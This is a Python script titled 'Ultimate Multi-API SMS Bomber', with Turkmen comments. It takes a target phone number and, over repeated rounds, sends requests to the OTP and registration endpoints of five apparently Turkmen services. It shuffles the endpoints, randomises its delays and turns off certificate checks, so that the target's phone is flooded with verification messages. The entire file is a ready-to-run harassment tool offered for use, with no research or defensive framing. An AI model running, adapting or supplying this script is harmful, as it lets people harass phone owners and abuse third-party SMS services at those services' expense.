#!/usr/bin/env python3
import time
import sys
import os
import ssl
import random
import json
from urllib import request, error

# Reňkler
G = '\033[92m'  # Ýaşyl
R = '\033[91m'  # Gyzyl
Y = '\033[93m'  # Sary
B = '\033[94m'  # Gök
C = '\033[96m'  # Turkuaz
M = '\033[95m'  # Magenta
W = '\033[0m'   # Ak

class SMSBomber:
    def __init__(self):
        self.stats = {
            "LinkMessenger": {"ok": 0, "fail": 0},
            "PostGov": {"ok": 0, "fail": 0},
            "Belet": {"ok": 0, "fail": 0},
            "Belgi": {"ok": 0, "fail": 0},
            "Saray": {"ok": 0, "fail": 0}
        }
        self.context = ssl._create_unverified_context()

    def print_banner(self):
        os.system('clear' if os.name == 'posix' else 'cls')
        banner = f"""{M}
     
    ULTIMATE MULTI-API SMS BOMBER
{W}"""
        print(banner)

    def send_request(self, url, method="POST", headers=None, data=None):
        try:
            if data and isinstance(data, dict):
                data = json.dumps(data).encode('utf-8')
            elif data and isinstance(data, str):
                data = data.encode('utf-8')

            req = request.Request(url, data=data, headers=headers or {}, method=method)
            with request.urlopen(req, context=self.context, timeout=10) as response:
                return response.getcode(), None
        except error.HTTPError as e:
            return e.code, str(e)
        except Exception as e:
            return 0, str(e)

    def api_linkmessenger(self, phone):
        # Format: +99361137165
        url = f"https://chat.linkmessenger.me/v1/accounts/sms/code/{phone}?client=android"
        headers = {"User-Agent": "okhttp/4.9.2"}
        code, err = self.send_request(url, method="GET", headers=headers)
        return code in [200, 201]

    def api_postgov(self, phone):
        # Format: 99361137165
        pure_phone = phone.replace("+", "")
        url = "https://billing.post.gov.tm/api/users/auth/otp"
        headers = {
            "User-Agent": "Dart/3.6 (dart:io)",
            "Content-Type": "application/json",
            "version": "5.1.4",
            "platform": "Android"
        }
        data = {"phone": pure_phone, "type": "register"}
        code, err = self.send_request(url, headers=headers, data=data)
        return code in [200, 201]

    def api_belet(self, phone):
        # Format: 99361137165
        pure_phone = phone.replace("+", "")
        url = "https://beletapis.com/api/v1/auth/sign-in?sign_in_type=1"
        headers = {
            "User-Agent": "belet_films_android",
            "Content-Type": "application/json",
            "x-platform": "Android"
        }
        data = {"phone": int(pure_phone)}
        code, err = self.send_request(url, headers=headers, data=data)
        return code in [200, 201]

    def api_belgi(self, phone):
        # Format: 61137165
        short_phone = phone[-8:]
        url = "https://ta.belgi.com.tm/api/v3/register"
        headers = {
            "User-Agent": "Toleg/2.11.0 (Android 11)",
            "Content-Type": "application/x-protobuf"
        }
        # Belgi ulanýan protobuf formaty gaty ýörite, ýöne tekst hökmünde ugradyp görýäris
        data = f"\n\x08{short_phone}\x12\x07Android\x1a\x0211*\x062.11.0"
        code, err = self.send_request(url, headers=headers, data=data)
        return code in [200, 201]

    def api_saray(self, phone):
        # Format: +99361137165
        url = "https://api.saray.tm/api/v1/accounts"
        headers = {
            "Content-Type": "application/json",
            "User-Agent": "Saray/4.3.8 (Android)"
        }
        data = {"phone": phone}
        code, err = self.send_request(url, headers=headers, data=data)
        return code in [200, 201]

    def start(self, phone, rounds, delay):
        # Telefon belgisini standartlaşdyrmak (+993XXXXXXXX)
        if not phone.startswith("+"):
            if phone.startswith("993"): phone = "+" + phone
            else: phone = "+993" + phone
        
        apis = [
            ("LinkMessenger", self.api_linkmessenger),
            ("PostGov", self.api_postgov),
            ("Belet", self.api_belet),
            ("Belgi", self.api_belgi),
            ("Saray", self.api_saray)
        ]

        print(f"\n{B}[!] Target: {G}{phone}{W}")
        print(f"{B}[!] Rounds: {G}{rounds}{W}, Delay: {G}{delay}s{W}\n")

        try:
            for r in range(1, rounds + 1):
                print(f"{C}--- Round {r}/{rounds} ---{W}")
                random.shuffle(apis) # API-leriň yzygiderliligini garyşdyrmak
                
                for name, func in apis:
                    print(f"[*] Sending via {name}...", end="\r")
                    success = func(phone)
                    if success:
                        self.stats[name]["ok"] += 1
                        print(f"{G}[+] {name}: SUCCESS      {W}")
                    else:
                        self.stats[name]["fail"] += 1
                        print(f"{R}[-] {name}: FAILED       {W}")
                    
                    time.sleep(random.uniform(1, 2)) # API-ler arasynda gysga arakesme
                
                if r < rounds:
                    print(f"\n{Y}[~] Waiting {delay}s for next round...{W}\n")
                    time.sleep(delay)
        except KeyboardInterrupt:
            print(f"\n{R}[!] Stopped by user.{W}")

        self.show_stats()

    def show_stats(self):
        print(f"\n{M}================ SUMMARY ================{W}")
        total_ok = 0
        total_fail = 0
        for name, s in self.stats.items():
            print(f"{B}{name:15}: {G}{s['ok']} OK {W}| {R}{s['fail']} FAIL{W}")
            total_ok += s['ok']
            total_fail += s['fail']
        print(f"{M}-----------------------------------------{W}")
        print(f"{Y}TOTAL SUCCESS: {G}{total_ok}{W}")
        print(f"{Y}TOTAL FAILED : {R}{total_fail}{W}")
        print(f"{M}========================================={W}\n")

if __name__ == "__main__":
    bomber = SMSBomber()
    bomber.print_banner()
    try:
        target = input(f"{Y}Target Phone (+993...): {W}").strip()
        if not target: sys.exit()
        
        rounds = int(input(f"{Y}Number of rounds (Default 1): {W}") or 1)
        delay = float(input(f"{Y}Delay between rounds (Default 5s): {W}") or 5.0)
        
        bomber.start(target, rounds, delay)
    except ValueError:
        print(f"{R}[-] Please enter valid numbers!{W}")
    except KeyboardInterrupt:
        print(f"\n{R}[!] Exiting...{W}")
